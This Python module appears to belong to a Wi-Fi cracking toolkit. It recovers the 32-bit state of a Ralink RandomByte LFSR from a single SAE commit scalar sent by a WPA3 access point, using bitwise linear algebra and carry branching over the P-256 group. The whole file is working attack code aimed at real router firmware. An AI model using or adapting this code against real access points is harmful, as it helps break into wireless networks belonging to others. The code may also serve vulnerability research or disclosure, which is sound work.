"""Recover the 32-bit RandomByte LFSR state from one AP SAE commit scalar (group 19).

Every bit of rand and mask is an XOR of state bits, so rand + mask = total is solved for the state from
its lowest bit up: a linear equation per bit once its carry is fixed, a branch per unknown carry.
"""

from typing import Optional

from wifit3.crack.prng import ralink_forward_stream

P256_ORDER = 0xFFFFFFFF00000000FFFFFFFFFFFFFFFFBCE6FAADA7179E84F3B9CAC2FC632551
MASK_256 = (1 << 256) - 1
STATE_BITS = 32
SCALAR_BITS = 256


def rand_and_mask(state: int) -> tuple[int, int]:
    stream = ralink_forward_stream(state, 64)
    return int.from_bytes(stream[:32], "big"), int.from_bytes(stream[32:], "big")


def scalar_of(rand: int, mask: int) -> int:
    """The C's candidate_is(): one conditional subtraction of r, truncated to 256 bits."""
    total = rand + mask
    if total >= P256_ORDER:
        total = (total - P256_ORDER) & MASK_256
    return total


COLUMNS = [rand_and_mask(1 << bit) for bit in range(STATE_BITS)]
RAND_BIT_COEFFICIENTS = [sum(((COLUMNS[state_bit][0] >> bit) & 1) << state_bit for state_bit in range(STATE_BITS))
                         for bit in range(SCALAR_BITS)]
MASK_BIT_COEFFICIENTS = [sum(((COLUMNS[state_bit][1] >> bit) & 1) << state_bit for state_bit in range(STATE_BITS))
                         for bit in range(SCALAR_BITS)]


def add_equation(equations: dict[int, tuple[int, int]], coefficients: int,
                 value: int) -> Optional[dict[int, tuple[int, int]]]:
    """``equations`` plus "the state bits set in ``coefficients`` XOR to ``value``", keyed by its
    highest state bit; None if that contradicts them."""
    while coefficients:
        pivot = coefficients.bit_length() - 1
        if pivot not in equations:
            extended = dict(equations)
            extended[pivot] = (coefficients, value)
            return extended
        pivot_coefficients, pivot_value = equations[pivot]
        coefficients ^= pivot_coefficients
        value ^= pivot_value
    if value:
        return None
    return equations


def solve(equations: dict[int, tuple[int, int]]) -> int:
    """The one state that satisfies ``STATE_BITS`` independent equations."""
    state = 0
    for pivot in sorted(equations):
        coefficients, value = equations[pivot]
        known_bits = coefficients & state & ~(1 << pivot)
        state |= (value ^ (known_bits.bit_count() & 1)) << pivot
    return state


def search_carries(total: int, bit: int, carry: int, equations: dict[int, tuple[int, int]]) -> list[int]:
    """States whose rand + mask is ``total``, given ``equations`` for the bits below ``bit`` and the
    ``carry`` into it."""
    if len(equations) == STATE_BITS:
        state = solve(equations)
        rand, mask = rand_and_mask(state)
        if rand + mask == total:
            return [state]
        return []
    if bit == SCALAR_BITS:
        return []
    total_bit = (total >> bit) & 1
    extended = add_equation(equations, RAND_BIT_COEFFICIENTS[bit] ^ MASK_BIT_COEFFICIENTS[bit], total_bit ^ carry)
    if extended is None:
        return []
    if total_bit ^ carry:
        return search_carries(total, bit + 1, carry, extended)
    states = []
    for rand_bit in (0, 1):
        guessed = add_equation(extended, RAND_BIT_COEFFICIENTS[bit], rand_bit)
        if guessed is not None:
            states += search_carries(total, bit + 1, rand_bit, guessed)
    return states


def recover_state(scalar: int) -> Optional[int]:
    """The RandomByte state whose stream yields ``scalar``, or None if no state does."""
    candidate_totals = [scalar + P256_ORDER, scalar + P256_ORDER + (1 << 256)]
    if scalar < P256_ORDER:
        candidate_totals.append(scalar)
    for total in candidate_totals:
        states = search_carries(total, 0, 0, {})
        if states:
            return states[0]
    return None
